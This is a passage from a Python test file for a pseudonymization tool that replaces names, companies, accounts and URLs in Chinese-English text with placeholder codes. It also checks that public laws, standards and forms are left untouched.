    ("Will Turner will come", (1,), "<人物1> will come"),
])
def test_a_known_person_keeps_one_code_wherever_it_is_him(text, ordinary, out):
    assert words(text, ordinary, dictionary=KNOWN)[1] == out


def test_names_like_words_from_the_model_the_dictionary_and_earlier_turns():
    """本机模型列的、词典里的、前几轮编过代号的，和平常的词同形的都不整篇换，一处一处问；「不换」里的不问。"""
    assert words("Penny 说 a penny", (2,), [("人物", "Penny")]) == ("【1 Penny】 说 a 【2 penny】", "<人物1> 说 a penny")
    assert words("Will Young 说 will young people come", (), [("人物", "Will Young")])[0] == "Will Young 说 【1 will】 【2 young】 people come"
    assert words("Mark 说周五来", (), dictionary=Dictionary(entries=(("人物", ("Mark",)),)))[1] == "<人物1> 说周五来"
    assert words("Mark 说周五来", (), dictionary=Dictionary(keep=("Mark",))) == ("", "Mark 说周五来")
    book = Codebook()
    assert words("Will 来了", (), book=book)[1] == "<姓名1> 来了"
    assert words("will Will come", (1,), book=book, turn=2)[1] == "will <姓名1> come"
    assert [(c["code"], c["value"]) for c in book.codes] == [("<姓名1>", "Will")]


def test_a_surname_first_that_is_a_word_too():
    assert words("Stone, Will (Finance)", (), dictionary=Dictionary([("人物", ["Will Stone"])]))[1] == "<人物1> (Finance)"


def test_a_company_called_by_a_common_word_is_still_replaced_everywhere():
    assert words("Orchard 发来账单，Orchard 的电话", (), [("公司", "Orchard")])[1] == "<公司1> 发来账单,<公司1> 的电话"


@pytest.mark.parametrize("entries, listed, text, out", [
    # 拼音全名连起来是个英文词（like、huge、wanting）
    ([("人物", ["李可"])], [], "Li Ke 说周三来，LI KE、Li-Ke、like88 在线", "<人物1> 说周三来,<人物1>、<人物1>、<账号1> 在线"),
    ([], [("人物", "Tim Ber"), ("人物", "Frank Lin")], "Tim Ber 和 Frank Lin 来", "<人物1> 和 <人物2> 来"),
    # 不是人的：公司、设备、账号、待确认的、「你」那一节的账号
    ([("公司", ["Compass"]), ("公司", ["Work Shop"]), ("设备", ["tiger"])], [], "Compass 的合同，Work Shop 的，tiger 掉线", "<公司1> 的合同,<公司2> 的,<设备1> 掉线"),
    ([("你", ["rusty"])], [], "rusty 登录", "你 登录"),
    ([], [("其他", "Phoenix")], "Phoenix 的进度", "<其他1> 的进度"),
    # 连写的用户名，和别的字母粘着，拆开写
    ([("人物", ["Will Young"])], [], "willyoung88 在线，the will young people make", "<账号1> 在线,the will young people make"),
    ([], [("人物", "Grace"), ("人物", "Will")], "SentGrace GraceReply graceCV.docx O'Will W/i/l/l", "Sent<人物1> <人物1>Reply <人物1>CV.docx O'<人物2> <人物2>"),
])
def test_writings_that_cannot_be_an_ordinary_word_are_replaced_without_asking(entries, listed, text, out):
    p = Pseudonymizer(Codebook(), Dictionary(entries), 1, listed)
    [shown] = p.settle([x := p.final_check(p.apply(normalize(text)))], spots := p.spots([x]), {s.n for s in spots})      # 问的几处都答「平常的词」
    assert shown == out


@pytest.mark.parametrize("entries, listed, text, out", [
    # 句号后面没有空格，不是网址；公开网站的网址不动
    ([], [("人物", "Grace")], "thanks Grace.In fact, grace.md", "thanks <人物1>.In fact, <人物1>.md"),
    ([], [("人物", "Grace")], "看 https://grace.gov.uk/ 和 https://grace.service.gov.uk/", "看 <网址1> 和 https://grace.service.gov.uk/"),
    ([], [("人物", "Ángel"), ("人物", "Rosé")], "Ángel 和 Rosé 来", "<人物1> 和 <人物2> 来"),
    # 复数、少了撇号的所有格
    ([], [("人物", "Will"), ("人物", "Grace"), ("人物", "Tom Baker")], "Wills phone, Graces email, the Bakers came, don't", "<人物1>s phone, <人物2>s email, the <姓名1>s came, don't"),
    # 并列的另一个人，后面只写姓的
    ([("人物", ["Will Harding"]), ("人物", ["张磊"])], [], "Will & Lei 周三来", "<人物1> & <人物2> 周三来"),
    ([], [], "同事 Grace Okafor 说周三来，Okafor 一家也来", "同事 <人物1> 说周三来,<姓名1> 一家也来"),
    ([], [], "客户 Priya 发来消息，负责人 Kieran，接手的 Oona 说，一个叫 Neve 的", "客户 <人物1> 发来消息,负责人 <人物2>,接手的 <人物3> 说,一个叫 <人物4> 的"),
    # 没列的名字，姓一起换
    ([], [], "Grace He 说好，Will York 来了", "<人物1> 说好,<人物2> 来了"),
    ([], [], "Will McCarthy、Grace O'Connor、Rose MacLeod、Mark D'Angelo", "<人物1>、<人物2>、<人物3>、<人物4>"),
    ([], [], "Grace Müller、Will Núñez、Grace de Souza、grace okafor、Grace  Bell、Will Stone88", "<人物1>、<人物2>、<人物3>、<人物4>、<人物5>、<账号1>"),
    ([], [], "Grace He said yes", "<姓名1> He said yes"),
])
def test_names_that_are_also_words_in_every_writing(entries, listed, text, out):
    p = Pseudonymizer(Codebook(), Dictionary(entries), 1, listed)
    [shown] = p.settle([x := p.final_check(p.apply(normalize(text)))], p.spots([x]), set())
    assert p.final_check(shown) == (out or normalize(text))


# ───────────── 公开的法律、标准、表格、考试、签证身份 ─────────────

# 名单里没有、只是几个平常的词拼成的规定名：列成项目的也可能是他自己的项目，照换
BUILT_FROM_WORDS = {"Appendix Continuous Residence", "Immigration Rules", "the Immigration Rules", "Consumer Rights Act", "School Admissions Code", "General Conditions", "Railway Byelaws",
                    "Lawful Development Certificate", "Specific Issue Order", "High Income Child Benefit Charge", "National Minimum Wage", "Animal Health Certificate",
                    "Emergency Travel Document", "Package Travel Regulations"}


@pytest.mark.parametrize("name", sorted(BUILT_FROM_WORDS))
def test_a_rule_name_listed_as_a_project_is_replaced(name):
    assert "<项目1>" in code(f"要看 {name} 是怎么规定的", [("项目", name)])


@pytest.mark.parametrize("name", [
    "《民法典》第577条", "《劳动合同法》第三十九条", "《工伤保险条例》", "P60", "PA1A", "C88", "CN22", "PSC", "MOT", "ILR", "ATAS", "EPC", "EICR", "UK261", "EU261", "UK GDPR", "GDPR", "ISO 8601",
    "ISO 27001", "BS 7671", "EN 71", "GB/T 7714", "GB/T 7714-2015", "SOC 2020", "SIC 2007", "IR35", "PAYE", "CPR Part 32", "CIDRA 2012", "Section 75", "Section 21",
    "section 20", "s.21", "Form N1", "Form C100", "Form 17", "Appendix FM", "Appendix FM-SE", "Appendix V", "Appendix Continuous Residence", "UKVI Appendix FM",
    "Immigration Rules", "the Immigration Rules", "paragraph 39B", "Data Protection Act 2018", "Consumer Rights Act 2015", "Consumer Rights Act",
    "section 75 of the Consumer Credit Act 1974", "Housing Act 2004", "Landlord and Tenant Act 1985", "Consumer Contracts Regulations 2013",
    "Working Time Regulations 1998", "School Admissions Code", "Highway Code", "Hague Convention", "Apostille", "Deed Poll", "IELTS", "IELTS for UKVI", "TOEFL",
    "A-level", "GCSE", "IB", "EAL", "EHCP", "Life in the UK Test", "Skilled Worker", "Graduate Route", "Right to Rent", "TDS", "DPS", "HPI", "AML",
    "Regulation (EU) 2016/679", "General Conditions", "Railway Byelaws", "GPDO", "Lawful Development Certificate", "Specific Issue Order",
    "High Income Child Benefit Charge", "Self Assessment", "National Minimum Wage", "Tax-Free Childcare", "Animal Health Certificate", "Emergency Travel Document",
    "《民法典》", "民法典第577条", "《个人所得税法》第六条", "消费者权益保护法", "劳动合同法实施条例", "HSK", "CET-6", "The Home Office", "Traffic Management Act 2004", "Fraud Act 2006", "Children Act 1989",
    "Employment Rights Act 1996", "Money Claim Online", "GDPR Article 6(1)(f)", "Article 6 GDPR", "Part 36", "CPR Part 36", "Equality Act 2010",
    "Renters' Rights Act 2025", "Package Travel Regulations", "Unfair Contract Terms Act 1977",
])
def test_public_rules_and_forms_stay(name):
    """谁都查得到的：本地模型列成哪一类都不换，再看一遍时列了也不换。列成项目的，只认名单里有的、写着年份的法律（下一个测试）。"""
    text = f"要看 {name} 是怎么规定的"
    for cat in ("机构", "证件", "号码", "单号", "其他", *(["项目"] if name not in BUILT_FROM_WORDS else [])):
        assert code(text, [(cat, name)]) == normalize(text), cat
        p = Pseudonymizer(Codebook(), Dictionary(), 1)
        assert p.scan(p.apply(text), [(cat, name)]) == normalize(text), cat


@pytest.mark.parametrize("name", [
    "《青石计划方案》", "青石计划管理条例", "《和周砚秋的约定》", "Larkfield School Admissions Code", "BRP RZ1234567", "MOT 4471902", "Kestrel Rules", "《云杉贸易有限公司考勤办法》", "Class 2B", "Flat 21",
    "Unit 5", "GWF071234567", "PCN LJ4471902A", "张明的做法", "Whitcombe Certificate", "Form 77291034", "Section Kestrel", "Ada", "Lisa", "Pat", "KF", "青石计划", "Bright Tax",
    "Northgate Scheme", "CAS E4G8WS0A01B0Q3", "CoS C2G7K12345Q", "EPC 8891-2230", "好办法", "Harrow Orders",
    "Thornbury Residents Rules 2025", "Okafor Family Protocol 2026", "Marlow Court Rules 2026", "Larkfield School Admissions Code 2026", "兰亭苑管理公约", "翠湖花园管理公约",
    "岚溪县新村村民公约", "青栎工作法", "李守法", "张明远家庭公约", "王建国疗法", "David Johnson Assessment", "LISA", "Form ABC-1234", "Part ABC1234XYZ", "Reg. AB1234CD", "Reg. AB12CDE",
    "Schedule KJT-4417.208.113", "Clause 4417",
])
def test_his_own_numbers_and_names_are_not_public_rules(name):
    """带着他自己号码的、他单位的规章、和法律的写法像的私人名字：照换。"""
    for cat in ("机构", "项目", "证件", "号码", "单号", "其他"):
        assert not open_name(name, cat), cat


@pytest.mark.parametrize("name, public", [("PCN 482", False), ("MOT-731", False), ("TB 205", False), ("EN 48213", False), ("QB20417-331", False), ("GB 123-456-789", False), ("UL 48213-117", False),
                                          ("ISO 8601", True), ("BS EN 61010", True), ("EN 71-3", True), ("GB 18401-2010", True)])
def test_what_is_listed_as_a_number_needs_more_to_be_a_standard(name, public):
    assert open_name(name, "单号") == public


def test_a_company_is_not_a_convention():
    assert not open_name("Swift Convention", "公司") and open_name("Hague Convention", "机构")
